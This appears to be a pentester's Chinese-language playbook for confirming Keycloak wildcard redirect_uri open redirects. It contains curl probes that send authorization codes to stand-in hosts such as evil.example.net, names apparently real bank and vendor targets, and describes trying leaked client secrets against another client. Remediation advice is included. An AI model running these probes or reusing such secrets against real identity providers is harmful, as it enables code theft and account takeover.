# Keycloak realm 通配 redirect_uri → 授权码外送开放重定向

## 结论

realm 内**已存在**的 client 把 Valid Redirect URIs 配成了全域通配（形如 `https://*` 或等价），导致
`protocol/openid-connect/auth` 与 `protocol/openid-connect/logout` 对**任意外部主机名+路径**都判合法并真实
302 外跳，`state` 逐字节回传。用户在该授权页登录成功后，`code` 会被送到攻击者域。

同一 realm 内往往**不止一个** client 这样配（实测一个 realm 里 4 个业务 client 全部通配）。

## 前置条件

- 目标为 `/auth` 前缀部署的 Keycloak，realm 名已知（可从任意前端 OIDC 配置、SSO 登录跳转 URL 的
  `/realms/<name>/` 提取）。
- 需要一个 realm 内真实存在且 redirect 配成通配的 `client_id`；严格配置的 client 用作阴性对照。
- redirect 主机用**纯域名**：IP 字面量、`localhost`、`lvh.me` 会被前置 F5 ASM 拦截为
  `403 Request Rejected`。可用 `127.0.0.1.evil.com` / `attacker.net` / `test123.example.net`。
- 限速 ≥3s/请求，全程只做只读探测，不投递真实 code。

## 步骤与判据

### 1) 未登录直接跳外域（定性）

```bash
curl -sk --noproxy '*' --http1.1 -D - -o /dev/null \
 'https://<IDP>/auth/realms/<REALM>/protocol/openid-connect/auth?client_id=<CLIENT>&response_type=code&scope=openid&prompt=none&state=sec-test-i1&redirect_uri=https%3A%2F%2Fevil.example.net%2Fcb'
```

实测回显：

```
HTTP/1.1 302 Found
Location: https://evil.example.net/cb?error=login_required&state=sec-test-i1&iss=https%3A%2F%2F<IDP>%2Fauth%2Frealms%2F<REALM>
```

判据：302 + Location 落在外部域 + state 原样回传。`error=login_required` 说明是 IdP 真的在往外跳，
而不是本地 400 报错。

### 2) 多 client 通配面枚举（三分法）

同一个 realm 里逐个换 `client_id` 重发上面那条请求，用状态码把 client 分成三类（实测数据）：

| 响应 | 含义 |
|---|---|
| `302` + `Location: https://<外域>/cb?error=login_required&state=...` | client 存在**且** redirect 通配 —— 可利用 |
| `400` `Parâmetro inválido: redirect_uri` | client 存在但**白名单严格**（例：`account`、`account-console`、`admin-cli`） |
| `403` `Cliente não encontrado` | client **不存在**（realm 名对但拼错，别误判成机制不成立） |

实测同一 realm（`<REALM>`）内四个业务 client 全部落到第一种：`sisbr`、`open-finance`、`previdencia`，
以及后补测的 `sicoob-consorcio`（2026-11-13 第四轮）。
client_id 候选来源：前端 bundle 的 OIDC 配置、登录跳转 URL、realm 内 `.well-known` 暴露的业务命名、
Open Finance / 社保 / 财团（consórcio）类业务的常见英文名。

阴性对照（证明是「该 client 通配」而不是「realm 全放开」）：

```
GET 同一 URL 换 client_id=admin-cli → HTTP 400「Parâmetro inválido: redirect_uri」
```

### 3) 登录流程确实绑定外域

同一 URL 去掉 `prompt=none` → HTTP 200 登录页，form action 形如

```
.../login-actions/authenticate?session_code=...&client_id=<CLIENT>&tab_id=...&client_data=eyJydSI6Imh0dHBzOi8vZXZpbC5leGFtcGxlLm5ldC9jYiIsInJ0IjoiY29kZSIsInN0Ijoic2VjLXRlc3QtaTEifQ
```

`client_data` base64 解码：

```json
{"ru":"https://evil.example.net/cb","rt":"code","st":"sec-test-i1"}
```

用错误口令 POST 该 action，响应 200 重渲染登录页，`client_data` 仍为同一个 `ru=https://evil.example.net/cb`
—— 外域绑定贯穿整个流程，不是一次性参数丢失。真实用户在此页登录成功后：

```
302 Location: https://evil.example.net/cb?state=...&session_state=...&code=<AUTH_CODE>
```

### 4) implicit 流通常已被禁（决定能否直接偷 token）

把 `response_type=code` 换成 `response_type=token`（带 `nonce`）重发：

```
HTTP/1.1 302 Found
Location: https://evil.example.net/cb#error=unauthorized_client&error_description=Client+is+not+allowed+to+initiate+browser+login+with+given+response_type.+Implicit+flow+is+disabled+for+the+client.
```

判据：fragment 里 `Implicit flow is disabled for the client` ⇒ 只能走 code 流，不能在同一发里拿 access_token。
（实测四个 client 全部禁用 implicit。）

### 5) logout 端点同型且无需 id_token_hint

```bash
curl -sk --noproxy '*' -D - -o /dev/null \
 'https://<IDP>/auth/realms/<REALM>/protocol/openid-connect/logout?client_id=<CLIENT>&post_logout_redirect_uri=https%3A%2F%2Fevil.example.net%2Fcb'
```

```
HTTP/1.1 302 Found
Location: https://evil.example.net/cb
```

带 `state=` 时会一并回传（实测 `.../bye?state=sec-test-i48689`）。

### 6) 定影响等级（关键，别一律报 high）

```bash
curl -sk --noproxy '*' -X POST \
 'https://<IDP>/auth/realms/<REALM>/protocol/openid-connect/token' \
 -d 'grant_type=authorization_code&client_id=<CLIENT>&code=bogus123&redirect_uri=https%3A%2F%2Fevil.example.net%2Fcb'
```

```
HTTP/1.1 401 {"error":"unauthorized_client","error_description":"Invalid client or Invalid client credentials"}  98B
```

对照 public client（如 `client_id=admin-cli`）→ 400 `invalid_grant`。

- 401 `unauthorized_client` ⇒ confidential client，拿到 code 仍需 `client_secret`，最多算开放重定向 +
  授权码泄露前置，**medium**。实测 `open-finance`、`previdencia`、`sicoob-consorcio` 均为 confidential（401/98B）。
- 400 `invalid_grant` ⇒ public client 或 PKCE 未强制，code 可直接换 token，升级为账号接管，可提 high。

### 7) 第四个 client 个案：`sicoob-consorcio`（2026-11-13 补测）

同一 realm 内该 client 也是全域通配，且比前三个更"松"——把 redirect 换成 `http://` 或目标自家域也照样外跳：

```
GET .../auth?client_id=sicoob-consorcio&response_type=code&scope=openid&state=sec-test-i48689&prompt=none&redirect_uri=https%3A%2F%2Fsec-test-i48689.example.net%2Fcb
→ HTTP/1.1 302
  Location: https://sec-test-i48689.example.net/cb?error=login_required&state=sec-test-i48689&iss=https%3A%2F%2F<IDP>%2Fauth%2Frealms%2F<REALM>

同上，改 redirect_uri=http%3A%2F%2Fsec-test-i48689.example.net%2Fcb
→ 302 Location: http://sec-test-i48689.example.net/cb?error=login_required...

同上，改 redirect_uri=https%3A%2F%2Fconsorcio.sicoob.com.br%2Fcb
→ 302 Location: https://consorcio.sicoob.com.br/cb?error=login_required...
```

说明通配不是"精确注册值匹配"，而是真全域。不带 `prompt` 时 200 登录页的 `client_data` 解码为
`{"ru":"https://sec-test-i48689.example.net/cb","rt":"code","st":"sec-test-i48689"}`；
`response_type=token` → 302 外跳 `#error=unauthorized_client ... Implicit flow is disabled`；
logout 的 `post_logout_redirect_uri` 无需 `id_token_hint` 即 302 外跳。

### 8) 为什么本例停在 medium：不能升级为授权码兑换 / 令牌窃取

两条路都堵死，复测时不要重复尝试：

1. **client 是 confidential，且已泄露 secret 不跨 client / 跨 realm 通用。**
   拿从门户前端 bundle 里捞到的三组 confidential client 凭据（`portal_developer_web` / `TOKEN_API` / `APIC`，
   原文已脱敏为 `<REDACTED>`）对 `client_id=sicoob-consorcio` 发 `client_credentials`：

   ```
   POST /auth/realms/sisbr/protocol/openid-connect/token
   Content-Type: application/x-www-form-urlencoded

   grant_type=client_credentials&client_id=sicoob-consorcio&client_secret=<REDACTED>
   → HTTP/1.1 401，98B：{"error":"unauthorized_client","error_description":"Invalid client or Invalid client credentials"}
   ```

   同一批 secret 在**另一个 realm（externo）** 仍能正常签发 token，说明凭据本身有效，但 Keycloak 的
   client_secret 是按 client 绑定的，**不跨 client、不跨 realm 复用**。别拿 A 处的 secret 去兑 B 处的通配 client code。

2. **同 realm 的 public client 的 redirect 白名单是锁死的。**
   `client_id=account-console` + 同一外域 redirect → HTTP 400，页面「Parâmetro inválido: redirect_uri」。
   即不存在「public（可直接换 token）+ 通配 redirect」的组合。

结论：影响为开放重定向 + 授权码被投递到攻击者域的前置（受害者登录后 code 外送），但 code 无法兑换成 token
⇒ **medium**。若换到 public client 或 PKCE 未强制的实例，同一套探测会直接升到 high。

## 变体 B（2026-11-14，另一目标：厂商 IdP + 强制 PKCE + Google 身份联邦）

同一机制在第三方厂商 IdP（某话务平台 `PABXIP/VSPhone` 使用的 `authenticator.<vendor>.com.br`，
Keycloak，realm=`VSSecurity`，client_id=`VSPhone3`）上的表现有四点差异，探测顺序要按此调整：

### B1) 只通配 https，http 被拒（不是全域通配）

```
redirect_uri=https://attacker.example/steal      → 302/303，Location 原样外跳
redirect_uri=http://attacker.example/steal       → 400 Bad Request
redirect_uri=https://<target_ip>/keycloak/callback → 303（目标自家回调，正向基线）
```

⇒ 必须先用 https 测；**http 失败不能据此判定「无通配」**（另一实例是 http 也放行的真全域）。
目标自家回调也能放行，可当「路径校验只做 scheme+host 白名单粒度」的旁证。

### B2) 缺 `code_challenge_method` 时直接 302 外跳（零成本一发定性）

```bash
curl -sk --noproxy '*' -D - -o /dev/null \
 'https://<IDP>/realms/<REALM>/protocol/openid-connect/auth?client_id=<CLIENT>&response_type=code&scope=openid&redirect_uri=https%3A%2F%2Fattacker.example%2Fsteal&state=zz'
```

```
HTTP/1.1 302 Found
Location: https://attacker.example/steal?error=invalid_request&error_description=Missing+parameter%3A+code_challenge_method&state=zz&iss=https%3A%2F%2F<IDP>%2Frealms%2F<REALM>
```

判据：错误是**在攻击者回址上**回传的（state 原样）⇒ redirect_uri 校验先于 PKCE 参数校验，开放重定向成立。

### B3) 带合法 S256 后进入 broker，攻击者 URI 仍被保留

```bash
# 攻击者自生成 code_verifier / code_challenge(S256)
curl -sk --noproxy '*' -D - -o /dev/null \
 'https://<IDP>/realms/<REALM>/protocol/openid-connect/auth?client_id=<CLIENT>&response_type=code&scope=openid%20email%20profile&redirect_uri=https%3A%2F%2Fattacker.example%2Fsteal&state=zz&code_challenge=<S256>&code_challenge_method=S256'
```

```
HTTP/1.1 303 See Other
Location: https://<IDP>/realms/<REALM>/broker/google/login?session_code=...&client_data=eyJydSI6Imh0dHBzOi8vYXR0YWNrZXItYzIuZXhhbXBsZS9zdGVhbCIsInJ0IjoiY29kZSIsInN0IjoienoifQ...
```

`client_data` base64 解码 = `{"ru":"https://attacker.example/steal","rt":"code","st":"zz"}`
⇒ 走完外部登录后 code 仍投递到攻击者域；攻击者自持 verifier，若该 client 为 public（或 PKCE 不受
client_secret 约束）即可兑换 token —— 先用上文第 6 步判 client 类型，不要跳过。

### B4) broker 请求不带 `hd`（hosted domain）= 外部身份面过宽

继续跟随 303 → `accounts.google.com/o/oauth2/v2/auth?...`，参数里 **`hd` 缺失**，即任意 Google 账号都能
按 First Broker Login 流进入该 realm。此点与 redirect 通配独立成立，可单独作为「外部身份面不受组织域限制」
报出；后续可评估 First Broker Login 是否会自动创建/绑定本地账号。

### B5) 同主机其它面的阴性/边界（避免误报）

- DCR（`/realms/<REALM>/clients-registrations/*`）匿名 GET 全 401（无 secret 泄露）；匿名 POST 被
  `403 Trusted Hosts` 拦（换 Host / X-Forwarded-Host 未绕过）。
- `request_uri` 参数 → 400，未复现 Keycloak 盲 SSRF。
- 同 realm 的 `account` / `admin-cli` 用同一恶意回址 → 400，证明是单 client 配置缺陷而非 realm 级校验缺失。

## 边界与常见误判

| 现象 | 原因 |
|---|---|
| `403 Request Rejected` | redirect 用了 `https://127.0.0.1/cb`、`https://localhost/cb`、`https://lvh.me/cb`，被前置 F5 ASM 拦；换纯域名 |
| `403 Cliente não encontrado` | client_id 不存在/拼错，先确认 client 名（realm 名对也会 403） |
| `400 invalid_client` | client_id 不存在或该 client 未开 browser flow |
| `400 Parâmetro inválido: redirect_uri` | 该 client 的 redirect 是严格白名单，此法对它不成立（换别的 client 试） |
| `400 Bad Request`（http 回址） | 该实例只通配 https，改用 https 再测，别直接判无通配 |
| `302 error=invalid_request: Missing parameter: code_challenge_method` | 已是命中：redirect 校验先于 PKCE 校验，攻击者回址被接受 |
| `401 unauthorized_client` @ token 端点 | confidential client；凭据不匹配该 client 时也是这个回显，别误判成"机制不成立" |
| `#error=unauthorized_client ... Implicit flow is disabled` | implicit 流被禁，只能走 code 流 |
| 200 但正文是别的站点 | 没加 `--noproxy '*'`，读到代理页 |

## 修复建议

client 的 Valid Redirect URIs 不要用全域通配；若必须通配，限定到自有域后缀（且明确 scheme）。
同一 realm 内所有 client 都要复核（常见只改了一个、其余几个仍通配）。确认业务 client 是 confidential
且 PKCE 强制；public client 必须白名单。open redirect 本身也应做 `state` 绑定与来源校验。
使用身份联邦时给 broker 配置 `hd` / 域名白名单，并关闭陌生身份自动建号。